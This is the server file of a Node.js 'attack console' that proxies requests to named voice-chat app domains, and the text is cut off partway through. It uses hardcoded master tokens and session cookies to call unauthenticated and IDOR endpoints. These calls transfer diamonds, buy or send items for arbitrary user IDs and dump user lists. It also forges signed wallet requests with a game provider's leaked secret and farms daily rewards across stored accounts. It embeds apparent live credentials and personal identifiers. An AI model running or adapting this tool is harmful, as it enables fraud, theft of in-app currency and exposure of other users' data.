// Big Star attack console — local Node.js harness (zero dependencies).
// Proxies requests to https://bigstarvoice.online server-side so the browser
// never hits CORS. Static token / session / api_token are kept here.
//
// Run:  node server.mjs   (then open http://localhost:31337)

import http from 'node:http';
import { readFile } from 'node:fs/promises';
import { readFileSync, writeFileSync } from 'node:fs';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import crypto from 'node:crypto';

const __dirname = dirname(fileURLToPath(import.meta.url));
const PORT = Number(process.env.PORT || 31337);
const HOST = process.env.HOST || '0.0.0.0';

const CONFIG = {
  baseUrl: process.env.DEFAULT_TARGET || 'https://bigstarvoice.online',
  userAgent: 'Dart/3.13 (dart:io)',
  masterToken: process.env.MASTER_TOKEN || 'mySuperSecretStaticToken123',
  apiToken: process.env.API_TOKEN || '817cbaeb0ef759519acf0f1727cb7c2d',
  sessionCookie: process.env.SESSION_COOKIE || 'PHPSESSID=896c8b59d3f3f120ee266f9eac1e3205',
};

// ---- WM Live accounts (multi-account) ----
// Accounts are added from the WM Daily tab. Credentials live server-side in
// console/.wm-accounts.json (git-ignored, mode 0600) or in WM_ACCOUNTS. The
// default single account is seeded from WM_EMAIL + WM_PASSWORD/.wm-password.
const WM = {
  base: String(process.env.WM_BASE || 'https://wmlive.microdesk.tech').replace(/\/+$/, ''),
  email: process.env.WM_EMAIL || 'neverseenbefore942@gmail.com',
  userId: Number(process.env.WM_USER_ID || 9920761),
  deviceId: process.env.WM_DEVICE_ID || 'hw-ff26f5cf794a05106712c3aa22cdde0d',
  appVersion: process.env.WM_APP_VERSION || '1.0.15+18',
};
const WM_ACCOUNTS_FILE = join(__dirname, '.wm-accounts.json');

function loadWmPassword() {
  if (process.env.WM_PASSWORD) return process.env.WM_PASSWORD;
  try {
    const saved = readFileSync(join(__dirname, '.wm-password'), 'utf8').trim();
    if (saved) return saved;
  } catch {}
  return '';
}
let WM_PASSWORD = loadWmPassword();

function wmNormalize(raw) {
  if (!raw || typeof raw !== 'object') return null;
  const email = String(raw.email || '').trim();
  const password = String(raw.password || '');
  const refreshToken = String(raw.refreshToken || '');
  if (!email || (!password && !refreshToken)) return null;
  const shortId = raw.shortId !== undefined && raw.shortId !== null ? String(raw.shortId) : '';
  return {
    id: String(raw.id || shortId || email),
    label: String(raw.label || raw.username || email.split('@')[0]),
    email,
    password,
    refreshToken,
    shortId,
    username: String(raw.username || ''),
    createdAt: String(raw.createdAt || new Date().toISOString()),
  };
}

function loadWmAccounts() {
  let list = [];
  let fileLoaded = false;
  try {
    const raw = JSON.parse(readFileSync(WM_ACCOUNTS_FILE, 'utf8'));
    if (Array.isArray(raw)) {
      list = raw.map(wmNormalize).filter(Boolean);
      fileLoaded = true;
    }
  } catch {}
  if (!fileLoaded && process.env.WM_ACCOUNTS) {
    try {
      const raw = JSON.parse(process.env.WM_ACCOUNTS);
      if (Array.isArray(raw)) list = raw.map(wmNormalize).filter(Boolean);
    } catch {}
  }
  if (!fileLoaded && !list.length && WM_PASSWORD) {
    const seed = wmNormalize({
      id: String(WM.userId), label: 'm222', email: WM.email,
      password: WM_PASSWORD, shortId: String(WM.userId), username: 'm222',
    });
    if (seed) list.push(seed);
  }
  return list;
}

let wmAccounts = loadWmAccounts();
let wmRaceBusy = false;

function wmSaveAccounts() {
  try {
    writeFileSync(WM_ACCOUNTS_FILE, JSON.stringify(wmAccounts, null, 2) + '\n', { mode: 0o600 });
  } catch {}
}

function wmPublicAccount(a) {
  return {
    id: a.id,
    label: a.label,
    email: a.email,
    shortId: a.shortId || '',
    username: a.username || '',
    hasRefreshToken: !!a.refreshToken,
  };
}

function wmFindAccount(id) {
  if (!id) return wmAccounts[0] || null;
  const key = String(id);
  return wmAccounts.find(a =>
    String(a.id) === key || String(a.shortId) === key || a.email === key
  ) || null;
}

function wmHeaders(token) {
  const h = {
    'content-type': 'application/json',
    accept: 'application/json',
    'user-agent': 'Dart/3.10 (dart:io)',
    'x-platform': 'android',
    'x-app-version': WM.appVersion,
    'x-device-os': 'Android 9 (SDK 28)',
    'x-device-model': 'samsung SM-N960F',
    'x-device-id': WM.deviceId,
    'accept-language': 'en',
  };
  if (token) h.authorization = 'Bearer ' + token;
  return h;
}

async function wmRequest(path, { method = 'GET', body, token } = {}) {
  const res = await fetch(WM.base + path, {
    method,
    headers: wmHeaders(token),
    body: body !== undefined ? JSON.stringify(body) : undefined,
  });
  const text = await res.text();
  let parsed = text;
  try { parsed = JSON.parse(text); } catch {}
  return { status: res.status, body: parsed, raw: text };
}

function wmApplyUser(account, user, body) {
  const u = user || {};
  if (account.shortId && Number(u.shortId) !== Number(account.shortId)) {
    const e = new Error('Those credentials belong to a different WM account (shortId ' + u.shortId + ').');
    e.code = 'wm_wrong_account';
    throw e;
  }
  account.shortId = String(u.shortId || account.shortId || '');
  account.username = u.username || u.displayName || account.username || '';
  if (!account.label || account.label === account.email) {
    account.label = account.username || account.label;
  }
  if (body.refreshToken) account.refreshToken = String(body.refreshToken);
  if (wmAccounts.includes(account)) wmSaveAccounts();
  return {
    token: body.accessToken,
    refreshToken: body.refreshToken || account.refreshToken || '',
    user: u,
    account,
  };
}

async function wmRefresh(account) {
  if (!account.refreshToken) {
    const e = new Error('No refresh token is saved for ' + account.email + '. Update the account in the WM Daily tab.');
    e.code = 'wm_refresh_missing';
    throw e;
  }
  const r = await wmRequest('/api/auth/refresh', {
    method: 'POST',
    body: { refreshToken: account.refreshToken },
  });
  const body = r.body || {};
  if (r.status !== 200 || !body.accessToken) {
    const e = new Error(body.message || ('WM refresh failed for ' + account.email + ' (HTTP ' + r.status + ').'));
    e.code = body.code || 'wm_refresh_failed';
    e.status = r.status;
    throw e;
  }
  return wmApplyUser(account, body.user || {}, body);
}

async function wmLogin(account) {
  if (!account) {
    const e = new Error('No WM account is configured. Add one in the WM Daily tab.');
    e.code = 'wm_account_missing';
    throw e;
  }

  let passwordError = null;
  if (account.password) {
    const r = await wmRequest('/api/auth/login', {
      method: 'POST',
      body: { email: account.email, password: account.password },
    });
    const body = r.body || {};
    if (r.status === 200 && body.accessToken) {
      return wmApplyUser(account, body.user || {}, body);
    }
    passwordError = new Error(body.message || ('WM login failed for ' + account.email + ' (HTTP ' + r.status + ').'));
    passwordError.code = body.code || 'wm_login_failed';
    passwordError.status = r.status;
    if (!account.refreshToken) throw passwordError;
  }

  if (account.refreshToken) {
    try {
      return await wmRefresh(account);
    } catch (refreshError) {
      if (passwordError) {
        const e = new Error(passwordError.message + ' Refresh token also failed: ' + refreshError.message);
        e.code = passwordError.code || 'wm_login_failed';
        e.status = passwordError.status;
        throw e;
      }
      throw refreshError;
    }
  }

  if (passwordError) throw passwordError;
  const e = new Error('That WM account has no password or refresh token saved. Update it in the WM Daily tab.');
  e.code = 'wm_password_missing';
  throw e;
}

async function wmLoginById(id) {
  const account = wmFindAccount(id);
  if (!account) {
    const e = new Error('WM account not found. Refresh the account list.');
    e.code = 'wm_account_missing';
    throw e;
  }
  return wmLogin(account);
}

async function wmDailyStatus(token) {
  const r = await wmRequest('/api/daily-rewards/status', { token });
  return r.body && r.body.data ? r.body.data : null;
}

async function wmWallet(token) {
  const r = await wmRequest('/api/profile/wallet', { token });
  return (r.body && typeof r.body === 'object') ? r.body : {};
}

// ---- login page + signed session cookie ----
const AUTH_USER = process.env.CONSOLE_USER || 'admin';

function loadPassword() {
  if (process.env.CONSOLE_PASS) return process.env.CONSOLE_PASS;
  const file = join(__dirname, '.console-password');
  try {
    const saved = readFileSync(file, 'utf8').trim();
    if (saved) return saved;
  } catch {}
  const generated = crypto.randomBytes(12).toString('hex');
  try { writeFileSync(file, generated + '\n', { mode: 0o600 }); } catch {}
  console.log('No CONSOLE_PASS set — generated password: ' + generated);
  console.log('(saved to ' + file + '; set CONSOLE_PASS to override)');
  return generated;
}

function loadSecret() {
  if (process.env.SESSION_SECRET) return process.env.SESSION_SECRET;
  const file = join(__dirname, '.console-secret');
  try {
    const saved = readFileSync(file, 'utf8').trim();
    if (saved) return saved;
  } catch {}
  const generated = crypto.randomBytes(32).toString('hex');
  try { writeFileSync(file, generated + '\n', { mode: 0o600 }); } catch {}
  return generated;
}

const AUTH_PASS = loadPassword();
const SESSION_SECRET = loadSecret();
const SESSION_TTL = 7 * 24 * 3600;

function safeEq(a, b) {
  const x = Buffer.from(String(a));
  const y = Buffer.from(String(b));
  if (x.length !== y.length) return false;
  return crypto.timingSafeEqual(x, y);
}

function cookieValue(req, name) {
  for (const part of String(req.headers.cookie || '').split(';')) {
    const i = part.indexOf('=');
    if (i < 0) continue;
    if (part.slice(0, i).trim() === name) return decodeURIComponent(part.slice(i + 1).trim());
  }
  return '';
}

function sign(value) {
  return crypto.createHmac('sha256', SESSION_SECRET).update(value).digest('base64url');
}

function makeSession(user) {
  const payload = Buffer.from(JSON.stringify({
    u: user, exp: Math.floor(Date.now() / 1000) + SESSION_TTL,
  })).toString('base64url');
  return payload + '.' + sign(payload);
}

function readSession(req) {
  const raw = cookieValue(req, 'bs_console');
  const dot = raw.lastIndexOf('.');
  if (dot < 1) return null;
  const payload = raw.slice(0, dot);
  const sig = raw.slice(dot + 1);
  if (!safeEq(sig, sign(payload))) return null;
  try {
    const data = JSON.parse(Buffer.from(payload, 'base64url').toString());
    if (!data.exp || data.exp < Math.floor(Date.now() / 1000)) return null;
    return data;
  } catch { return null; }
}

function isHttps(req) {
  return !!(req.socket.encrypted ||
    String(req.headers['x-forwarded-proto'] || '').split(',')[0].trim() === 'https');
}

function sessionCookie(req, value, maxAge) {
  return 'bs_console=' + value + '; Path=/; HttpOnly; SameSite=Lax; Max-Age=' + maxAge +
    (isHttps(req) ? '; Secure' : '');
}

const loginHits = new Map();
function loginRateLimited(ip) {
  const now = Date.now();
  const e = loginHits.get(ip) || { n: 0, t: now };
  if (now - e.t > 10 * 60 * 1000) { e.n = 0; e.t = now; }
  e.n += 1;
  loginHits.set(ip, e);
  return e.n > 10;
}

function loginPage(error, user) {
  return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Sign in — Big Star Console</title>
<link rel="preconnect" href="https://fonts.googleapis.com">
<link href="https://fonts.googleapis.com/css2?family=Manrope:wght@600;800&family=Inter:wght@400;500;600&display=swap" rel="stylesheet">
<style>
  :root { --bg:#F3F0E8; --surface:#FFFEFA; --text:#30382F; --muted:#77796F; --accent:#B96545; --accent-h:#A5563A; --border:#E4E0D6; --err:#B64D43; }
  * { box-sizing: border-box; }
  body { margin:0; min-height:100vh; display:grid; place-items:center; background:var(--bg);
         font:400 14px/1.55 Inter, system-ui, sans-serif; color:var(--text); padding:24px; }
  .wrap { width:100%; max-width:390px; }
  .brand { display:flex; align-items:center; gap:12px; margin-bottom:22px; }
  .mark { width:40px; height:40px; border-radius:9px; background:var(--accent); display:grid; place-items:center; color:#fff; }
  .brand b { font-family:Manrope, sans-serif; font-size:16px; font-weight:800; display:block; line-height:1.2; }
  .brand span { font-size:12px; color:var(--muted); }
  .card { background:var(--surface); border:1px solid var(--border); border-radius:12px; padding:26px 24px; box-shadow:0 10px 30px rgba(48,56,47,.07); }
  h1 { font-family:Manrope, sans-serif; font-size:20px; font-weight:800; margin:0 0 4px; letter-spacing:-.3px; }
  .sub { color:var(--muted); font-size:12.5px; margin:0 0 20px; }
  label { display:block; font-size:11.5px; font-weight:600; color:#5F655B; margin:0 0 6px; }
  input { width:100%; height:40px; padding:0 12px; border:1px solid #DCD6C7; border-radius:7px;
          background:#fff; font:400 14px Inter, sans-serif; color:var(--text); }
  input:focus { outline:none; border-color:var(--accent); box-shadow:0 0 0 3px rgba(185,101,69,.13); }
  .field { margin-bottom:14px; }
  button { width:100%; height:40px; border:1px solid var(--accent); border-radius:7px; background:var(--accent);
           color:#FFF7F3; font:600 13px Inter, sans-serif; cursor:pointer; margin-top:4px; }
  button:hover { background:var(--accent-h); border-color:var(--accent-h); }
  .err { background:#F9ECEA; border:1px solid #E9CFCB; color:#94413A; border-radius:7px;
         padding:9px 11px; font-size:12.5px; margin-bottom:14px; }
  .foot { text-align:center; font-size:11px; color:#A3A599; margin-top:16px; }
</style>
</head>
<body>
  <div class="wrap">
    <div class="brand">
      <div class="mark">
        <svg width="18" height="18" viewBox="0 0 24 24" fill="currentColor" aria-hidden="true"><path d="M12 2.5l2.9 6.3 6.9.8-5.1 4.7 1.4 6.8L12 17.9 5.9 20.6l1.4-6.8L2.2 9.6l6.9-.8z"/></svg>
      </div>
      <div><b>Big Star</b><span>Administration</span></div>
    </div>
    <div class="card">
      <h1>Sign in</h1>
      <p class="sub">Enter the console credentials to continue.</p>
      ${error ? `<div class="err">${error}</div>` : ''}
      <form method="post" action="/login" autocomplete="off">
        <div class="field">
          <label for="username">Username</label>
          <input id="username" name="username" value="${user || ''}" autocomplete="username" required autofocus>
        </div>
        <div class="field">
          <label for="password">Password</label>
          <input id="password" name="password" type="password" autocomplete="current-password" required>
        </div>
        <button type="submit">Sign in</button>
      </form>
    </div>
    <div class="foot">Private console — authorised access only.</div>
  </div>
</body>
</html>`;
}

// Active upstream target. Switchable from the console header (/api/target).
const DOMAINS = ['https://bigstarvoice.online', 'https://fairystarvoice.online', 'https://kingstarvoice.online'];
let TARGET = CONFIG.baseUrl;

function setTarget(v) {
  const s = String(v || '').trim().replace(/\/+$/, '');
  if (!/^https:\/\/[a-z0-9.-]+$/i.test(s)) return false;
  TARGET = s;
  return true;
}

// Forward a request to the target backend.
async function forward(path, { method = 'GET', body, form, auth = 'static', cookie = false } = {}) {
  const url = TARGET + (path.startsWith('/') ? path : '/' + path);
  const headers = { 'user-agent': CONFIG.userAgent, 'accept': 'application/json' };
  if (auth === 'static') headers['authorization'] = `Bearer ${CONFIG.masterToken}`;
  if (auth === 'api') headers['authorization'] = `Bearer ${CONFIG.apiToken}`;
  if (cookie) headers['cookie'] = CONFIG.sessionCookie;

  const opts = { method, headers };
  if (form !== undefined && form !== null) {
    opts.body = new URLSearchParams(form).toString();
    headers['content-type'] = 'application/x-www-form-urlencoded';
  } else if (body !== undefined && body !== null) {
    opts.body = typeof body === 'string' ? body : JSON.stringify(body);
    headers['content-type'] = 'application/json';
  }

  const res = await fetch(url, opts);
  const text = await res.text();
  let parsed = text;
  try { parsed = JSON.parse(text); } catch {}
  return { status: res.status, body: parsed, raw: text };
}

// ---------- game provider wallet (Hiveplay / duolefast) ----------
// The provider signs requests with an appSecret that ships inside the public
// game JavaScript and encrypts the payload with AES-128-ECB. These helpers
// reproduce that scheme so the console can demonstrate the flaw.
const GAME = {
  appId: 300000,
  appSecret: 'F3A79528C4C803C940E061F8EDB3F0C7',
  customKey: 'B805E08566288D0105F6F79297D1BF84',
  host: 'api2025.raintuzi88.com',
  basePath: '/v1/h5-game/',
};

function gameKey(g) {
  return Buffer.from(GAME.appSecret.substr(g, 16).toLowerCase(), 'utf8');
}
function gameSign(obj) {
  const keys = Object.keys(obj).filter(k => k !== 'appId' && k !== 'sign' && obj[k] !== null && obj[k] !== undefined && String(obj[k]).length > 0).sort();
  const kv = keys.map(k => k + '=' + (typeof obj[k] === 'object' ? JSON.stringify(obj[k]) : obj[k]));
  return crypto.createHash('md5').update('appid=' + obj.appId + '&' + kv.join('&') + '&appsecret=' + GAME.appSecret).digest('hex');
}
function gameEncrypt(obj) {
  const g = Math.floor(16 * Math.random());
  const plain = Buffer.from(Buffer.from(JSON.stringify(obj), 'utf8').toString('base64'), 'utf8');
  const c = crypto.createCipheriv('aes-128-ecb', gameKey(g), null);
  const v = Buffer.concat([c.update(plain), c.final()]).toString('base64');
  const ck = GAME.customKey;
  return { data: v + ck.slice(0, 6) + ('0' + g).slice(-2) + ck.slice(6, 21) + GAME.appId + ck.slice(21) };
}
function gameDecrypt(data) {
  const tail = 6 + 2 + 15 + String(GAME.appId).length + 11;
  const v = data.slice(0, data.length - tail);
  const g = parseInt(data.slice(data.length - (2 + 15 + String(GAME.appId).length + 11), data.length - (15 + String(GAME.appId).length + 11)), 10);
  const d = crypto.createDecipheriv('aes-128-ecb', gameKey(g), null);
  const plain = Buffer.concat([d.update(Buffer.from(v, 'base64')), d.final()]).toString('utf8');
  return { g, json: JSON.parse(Buffer.from(plain, 'base64').toString('utf8')) };
}
async function gameCall(api, payload) {
  const body = Object.assign({}, payload);
  body.appId = GAME.appId;
  body.sign = gameSign(body);
  const res = await fetch('https://' + GAME.host + GAME.basePath + api, {
    method: 'POST',
    headers: { 'content-type': 'application/json;charset=UTF-8', 'accept-language': 'en-US', 'user-agent': 'Mozilla/5.0' },
    body: JSON.stringify(gameEncrypt(body)),
  });
  const text = await res.text();
  let parsed = text; try { parsed = JSON.parse(text); } catch {}
  return { status: res.status, body: parsed };
}

const server = http.createServer(async (req, res) => {
  const send = (code, obj) => {
    res.writeHead(code, {
      'content-type': 'application/json',
      // CORS so the standalone dashboard.html (opened from file:// or another
      // origin) can reach this local proxy.
      'access-control-allow-origin': '*',
      'access-control-allow-methods': 'GET, POST, OPTIONS',
      'access-control-allow-headers': 'content-type, authorization, cookie',
    });
    if (req.method === 'OPTIONS') { res.end(); return; }
    res.end(typeof obj === 'string' ? obj : JSON.stringify(obj));
  };

  // Answer preflight before routing. The dashboard is opened from file://, so
  // its origin is "null" and every JSON POST is preceded by an OPTIONS request.
  // Route handlers answer unknown methods with 4xx, which would fail the
  // preflight check.
  if (req.method === 'OPTIONS') return send(200, {});

  const url = new URL(req.url, `http://localhost:${PORT}`);
  const route = url.pathname;

  if (route === '/healthz') {
    res.writeHead(200, { 'content-type': 'text/plain' });
    return res.end('ok');
  }

  if (route === '/login') {
    if (req.method === 'GET') {
      res.writeHead(200, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' });
      return res.end(loginPage('', ''));
    }
    if (req.method === 'POST') {
      const ip = (req.socket.remoteAddress || '') + '|' + (req.headers['x-forwarded-for'] || '');
      if (loginRateLimited(ip)) {
        res.writeHead(429, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' });
        return res.end(loginPage('Too many attempts. Wait 10 minutes and try again.', ''));
      }
      const raw = await readRaw(req);
      const form = new URLSearchParams(raw);
      const user = String(form.get('username') || '');
      const pass = String(form.get('password') || '');
      if (safeEq(user, AUTH_USER) && safeEq(pass, AUTH_PASS)) {
        res.writeHead(302, {
          'set-cookie': sessionCookie(req, makeSession(user), SESSION_TTL),
          location: '/',
          'cache-control': 'no-store',
        });
        return res.end();
      }
      res.writeHead(401, { 'content-type': 'text/html; charset=utf-8', 'cache-control': 'no-store' });
      return res.end(loginPage('Wrong username or password.', user.replace(/[<>&"]/g, '')));
    }
  }

  if (route === '/logout') {
    res.writeHead(302, {
      'set-cookie': sessionCookie(req, '', 0),
      location: '/login',
      'cache-control': 'no-store',
    });
    return res.end();
  }

  if (!readSession(req)) {
    if (route.startsWith('/api/')) return send(401, { error: 'unauthorized' });
    res.writeHead(302, { location: '/login', 'cache-control': 'no-store' });
    return res.end();
  }

  try {
    // ---------- static UI ----------
    const STATIC_FILES = { '/': 'index.html', '/index.html': 'index.html', '/blocks': 'index.html', '/app.css': 'app.css', '/app.js': 'app.js', '/dx.js': 'dx.js', '/game.js': 'game.js', '/coinseller.js': 'coinseller.js', '/account.js': 'account.js', '/giftws.js': 'giftws.js', '/agency.js': 'agency.js', '/friends.js': 'friends.js', '/chat.js': 'chat.js', '/chat.css': 'chat.css', '/nav.js': 'nav.js', '/picker.js': 'picker.js', '/rooms.js': 'rooms.js', '/reorg.js': 'reorg.js', '/subtabs.js': 'subtabs.js', '/roomlive.js': 'roomlive.js', '/fans.js': 'fans.js', '/leaderboard.js': 'leaderboard.js', '/myfans.js': 'myfans.js', '/credleak.js': 'credleak.js', '/blocks.js': 'blocks.js' };
    if (STATIC_FILES[route]) {
      const ext = route.endsWith('.css') ? 'text/css; charset=utf-8' : (route.endsWith('.js') ? 'text/javascript; charset=utf-8' : 'text/html; charset=utf-8');
      const file = await readFile(join(__dirname, 'public', STATIC_FILES[route]), 'utf8');
      res.writeHead(200, { 'content-type': ext });
      return res.end(file);
    }

    // ---------- data ----------
    if (route === '/api/config') return send(200, { baseUrl: TARGET, domains: DOMAINS });

    if (route === '/api/users') {
      const q = url.searchParams;
      const qs = new URLSearchParams();
      for (const k of ['limit', 'offset', 'search', 'user_id']) if (q.get(k)) qs.set(k, q.get(k));
      const path = '/get_all_users.php' + (qs.toString() ? '?' + qs.toString() : '');
      const r = await forward(path, { auth: 'static' });
      return send(r.status, r.body);
    }

    if (route === '/api/mall') {
      const r = await forward('/mall_api.php', { auth: 'static' });
      return send(r.status, r.body);
    }

    // ---------- mall admin (mall_management.php — NO auth required) ----------
    if (route === '/api/mall-admin') {
      const b = await readBody(req);
      const form = { action: b.action, ...(b.fields || {}) };
      const r = await forward('/mall_management.php', { method: 'POST', form });
      return send(r.status, r.body);
    }

    if (route === '/api/mall-admin/items') {
      const r = await forward('/mall_management.php', {
        method: 'POST',
        form: { action: 'get_all_items', limit: url.searchParams.get('limit') || '200' },
      });
      return send(r.status, r.body);
    }

    // ---------- room themes (custom_room_themes_api.php — NO auth required) ----------
    if (route === '/api/themes') {
      const r = await forward('/custom_room_themes_api.php?action=get_available_themes');
      return send(r.status, r.body);
    }

    if (route === '/api/theme-purchase') {
      const b = await readBody(req);
      const r = await forward('/custom_room_themes_api.php', {
        method: 'POST',
        form: { action: 'purchase_theme', user_id: b.user_id, theme_id: b.theme_id, room_id: b.room_id },
      });
      return send(r.status, r.body);
    }

    // ---------- item purchase / exchange (no auth, arbitrary user_id) ----------
    if (route === '/api/purchase-item') {
      const b = await readBody(req);
      const form = { user_id: b.user_id, item_id: b.item_id };
      if (b.days) form.days = b.days;
      const r = await forward('/purchase_item.php', { method: 'POST', form });
      return send(r.status, r.body);
    }

    if (route === '/api/exchange-diamond') {
      const b = await readBody(req);
      const r = await forward('/exchange_diamond_to_gold.php', {
        method: 'POST',
        form: { user_id: b.user_id, diamond_coins: b.diamond_coins },
      });
      return send(r.status, r.body);
    }

    // ---------- more IDOR reads ----------
    if (route === '/api/backpack') {
      const r = await forward(`/get_backpack.php?user_id=${url.searchParams.get('user_id')}`);
      return send(r.status, r.body);
    }

    if (route === '/api/visitors') {
      const r = await forward(`/profile_visitor_count.php?profile_user_id=${url.searchParams.get('user_id')}`);
      return send(r.status, r.body);
    }

    if (route === '/api/agencies') {
      const r = await forward('/get_all_agencies.php');
      return send(r.status, r.body);
    }

    if (route === '/api/antiban-users') {
      const r = await forward('/admin_antiban_kick.php', {
        method: 'POST',
        form: { action: 'get_all_users', limit: url.searchParams.get('limit') || '2000' },
      });
      return send(r.status, r.body);
    }

    if (route === '/api/send-item') {
      const { user_id, item_id, days } = await readBody(req);
      if (!user_id || !item_id) return send(400, { error: 'user_id and item_id required' });
      const payload = { user_id, item_id };
      if (days !== undefined && days !== null && days !== '') payload.days = days;
      const r = await forward('/admin_send_item.php', { method: 'POST', body: payload });
      return send(r.status, r.body);
    }

    if (route === '/api/balance') {
      const id = url.searchParams.get('user_id');
      const r = await forward(`/User_Coins_Balance_API.php?user_id=${id}`, { auth: 'static' });
      return send(r.status, r.body);
    }

    if (route === '/api/transaction-history') {
      const id = url.searchParams.get('user_id');
      const type = url.searchParams.get('type') || 'all';
      const r = await forward(`/TransactionHistoryApi.php?user_id=${id}&type=${type}`, { auth: 'static' });
      return send(r.status, r.body);
    }

    if (route === '/api/transfer') {
      const b = await readBody(req);
      const r = await forward('/transfer_diamonds_user_to_user.php', {
        method: 'POST', body: b, auth: 'static',
      });
      return send(r.status, r.body);
    }

    // ---------- gift / coin-send side ----------
    if (route === '/api/gifts') {
      const r = await forward('/get_all_gifts.php?limit=106', { auth: 'static' });
      return send(r.status, r.body);
    }

    if (route === '/api/received-gifts') {
      const id = url.searchParams.get('user_id');
      const r = await forward(`/received_gifts_api.php?user_id=${id}`, { auth: 'static' });
      return send(r.status, r.body);
    }

    // send_gift.php (JSON body, Bearer api_token)
    if (route === '/api/send-gift') {
      const b = await readBody(req);
      const r = await forward('/send_gift.php', { method: 'POST', body: b, auth: 'api' });
      return send(r.status, r.body);
    }

    // private_red_envelope.php (form body, api_token in form)
    if (route === '/api/red-envelope') {
      const b = await readBody(req);
      const r = await forward('/private_red_envelope.php', {
        method: 'POST',
        form: { action: 'send', user_id: b.user_id, receiver_id: b.receiver_id, amount: b.amount, api_token: CONFIG.apiToken },
      });
      return send(r.status, r.body);
    }

    // ---------- game provider wallet demo ----------
    if (route === '/api/game/session') {
      const b = await readBody(req);
      const r = await forward('/hiveplay_session.php', {
        method: 'POST',
        body: { user_id: String(b.user_id || '60080090'), game_id: Number(b.game_id || 851) },
        auth: 'none',
      });
      return send(r.status, r.body);
    }

    if (route === '/api/game/balance') {
      const b = await readBody(req);
      for (const k of ['ss_token', 'access_token', 'bizUid']) {
        if (!b[k]) return send(400, { error: k + ' is required' });
      }
      try {
        const payload = {
          newBizUId: '0',
          bizUid: String(b.bizUid),
          ss_token: b.ss_token,
          bizGameId: Number(b.bizGameId || 12150),
          bizAppId: String(b.bizAppId || '100210'),
          access_token: b.access_token,
          deviceId: b.deviceId || '3d2d582a-ea16-4825-bd24-2ffc2df5c479',
          gameId: Number(b.gameId || 818),
          siteId: Number(b.siteId || 818),
          unionId: Number(b.unionId || 688),
          timestamp: Date.now(),
          version: '1.1.3',
          terminalSource: 2,
        };
        const r = await gameCall('getBalance', payload);
        return send(200, { ok: true, request: payload, response: r.body, http: r.status });
      } catch (e) {
        return send(500, { error: String(e) });
      }
    }

    if (route === '/api/game/decrypt') {
      const b = await readBody(req);
      if (!b.data) return send(400, { error: 'data required' });
      try { return send(200, { ok: true, decoded: gameDecrypt(b.data) }); }
      catch (e) { return send(400, { ok: false, error: String(e) }); }
    }

    // ---------- WM Live accounts ----------
    if (route === '/api/wm/accounts') {
      if (req.method === 'GET') {
        return send(200, { ok: true, accounts: wmAccounts.map(wmPublicAccount) });
      }
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const b = await readBody(req);
      if (b.confirm !== 'SAVE') return send(400, { ok: false, code: 'confirm_required', message: 'Send confirm: "SAVE".' });
      const email = String(b.email || '').trim().toLowerCase();
      const password = String(b.password || '');
      const refreshToken = String(b.refreshToken || '').trim();
      const label = String(b.label || '').trim();
      if (!/^[^@\s]+@[^@\s]+\.[^@\s]+$/.test(email)) {
        return send(400, { ok: false, code: 'invalid_email', message: 'Enter a valid email address.' });
      }
      if (!password && !refreshToken) {
        return send(400, { ok: false, code: 'missing_credentials', message: 'Enter the password or a refresh token.' });
      }
      if (password && password.length < 6) {
        return send(400, { ok: false, code: 'weak_password', message: 'The WM password looks too short.' });
      }
      try {
        const temp = { email, password, refreshToken, shortId: '', username: '' };
        const { user } = await wmLogin(temp);
        const savedRefresh = temp.refreshToken || refreshToken;
        const shortId = String(user.shortId || '');
        const username = user.username || user.displayName || '';
        let existing = wmAccounts.find(a => shortId && String(a.shortId) === shortId) ||
          wmAccounts.find(a => a.email === email) || null;
        // Remove any stale record with the same shortId/email so the verified
        // credentials replace it instead of creating a duplicate.
        wmAccounts = wmAccounts.filter(a =>
          !(a === existing ||
            (shortId && String(a.shortId) === shortId) ||
            a.email === email));
        const next = {
          id: shortId || (existing && existing.id) || email,
          label: label || username || (existing && existing.label) || email.split('@')[0],
          email,
          password: password || (existing && existing.password) || '',
          refreshToken: savedRefresh || (existing && existing.refreshToken) || '',
          shortId,
          username,
          createdAt: (existing && existing.createdAt) || new Date().toISOString(),
        };
        wmAccounts.push(next);
        wmSaveAccounts();
        return send(200, {
          ok: true,
          account: wmPublicAccount(next),
          accounts: wmAccounts.map(wmPublicAccount),
        });
      } catch (e) {
        return send(e.code === 'wm_password_missing' ? 503 : 400, {
          ok: false, code: e.code || 'wm_login_failed', message: e.message,
        });
      }
    }

    if (route === '/api/wm/accounts/delete') {
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
      const b = await readBody(req);
      if (b.confirm !== 'DELETE') return send(400, { ok: false, code: 'confirm_required', message: 'Send confirm: "DELETE".' });
      const key = String(b.id || '');
      const before = wmAccounts.length;
      wmAccounts = wmAccounts.filter(a =>
        String(a.id) !== key && String(a.shortId) !== key && a.email !== key);
      if (wmAccounts.length === before) {
        return send(404, { ok: false, code: 'not_found', message: 'Account not found.' });
      }
      wmSaveAccounts();
      return send(200, { ok: true, accounts: wmAccounts.map(wmPublicAccount) });
    }

    // ---------- WM Live daily reward booster ----------
    if (route === '/api/wm/status') {
      if (req.method !== 'GET') return send(405, { ok: false, error: 'method not allowed' });
      try {
        const { token, user, account } = await wmLoginById(url.searchParams.get('accountId') || '');
        const [status, wallet] = await Promise.all([wmDailyStatus(token), wmWallet(token)]);
        if (!status) return send(502, { ok: false, code: 'wm_status_failed', message: 'WM did not return daily status.' });
        const reward = (status.rewards || []).find(r => r.day === status.currentDay) || null;
        return send(200, {
          ok: true,
          account: {
            id: account.id, label: account.label, email: account.email,
            shortId: user.shortId, username: user.username, displayName: user.displayName,
          },
          coins: wallet.coins ?? null,
          diamonds: wallet.diamonds ?? null,
          day: status.currentDay,
          canClaim: !!status.canClaim,
          rewardAmount: reward ? reward.amount : null,
          lastClaimedAt: status.lastClaimedAt || null,
          nextClaimAvailableAt: status.nextClaimAvailableAt || null,
          totalClaims: status.totalClaims ?? null,
          claimedDays: status.claimedDays || [],
        });
      } catch (e) {
        return send(e.code === 'wm_password_missing' ? 503 : (e.code === 'wm_account_missing' ? 400 : 502), {
          ok: false, code: e.code || 'wm_error', message: e.message,
        });
      }
    }

    // Deprecated single-account setter; the Accounts card replaces it.
    if (route === '/api/wm/config') {
      if (req.method !== 'POST') return send(405, { ok: false, error: 'method not allowed' });
